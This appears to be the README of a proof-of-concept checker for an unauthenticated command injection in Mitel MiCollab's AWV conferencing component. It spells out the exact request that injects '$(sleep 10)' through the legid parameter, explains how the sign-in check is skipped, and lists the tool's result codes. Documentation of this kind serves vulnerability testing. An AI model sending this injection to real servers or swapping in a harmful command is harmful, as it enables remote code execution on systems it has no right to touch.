# CVE-2026-146888 — Mitel MiCollab AWV command injection (time-based PoC)

Unauthenticated OS command injection in the Audio, Web and Video Conferencing (AWV) component of Mitel MiCollab.

- Vendor advisory: MISA-2026-0015
- Affected: MiCollab 10.3 (10.3.0.18) and earlier
- Fixed: MiCollab 10.3 HF1 (10.3.0.105)
- CVSS 3.1: 9.0 (AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:H)

## Requirement

`vcs_call` requires a **valid active conference call identifier** (`call_callid`) — a call id of a live
conference on that server (e.g. a `call_url.call_id` value). Without one the server answers
`4015 Call ID invalid` and nothing is executed. This is the `AC:H` precondition of the CVSS vector.

## Usage

    python3 poc.py https://<micollab-host> --call-id <active-conference-call-id>

Optional: `--sleep` (default 10), `--timeout` (default sleep + 30).

One GET request is sent:

    /awcuser/cgi-bin/vcs_call?action=hold&calltype=conference&call_callid=<id>&legid=$(sleep 10)&suppress_signin=1

## How it works

`suppress_signin=1` makes `vcs_init` skip the sign-in cookie check. `legid` is passed unquoted into
`/usr/awc/tns/tpclient leg.hold <call_callid> <legid>` through a shell, so `$(sleep N)` runs. The CGI
returns no command output, so this PoC measures the response time instead of writing a marker.

## Result and exit codes

    VULNERABLE       response delayed by the sleep time -> command ran    exit 0
    NOT-VULNERABLE   sign-in check rejected the request (code 1500)       exit 1
    UNDETERMINED     call identifier rejected (code 4015), or
                     no delay and no known error signature                exit 2

## Notes

- Validated with a file-writing payload at the same `legid` injection point on MiCollab 9.8 SP2
  (AWV 9.8.2.3-1): the command ran as `www`. The sleep payload only delays the response.
- The injected substitution expands to an empty leg id, so no conference state is changed.
- MiCollab uses a self-signed certificate by default; the script does not verify TLS.

For authorised testing only.
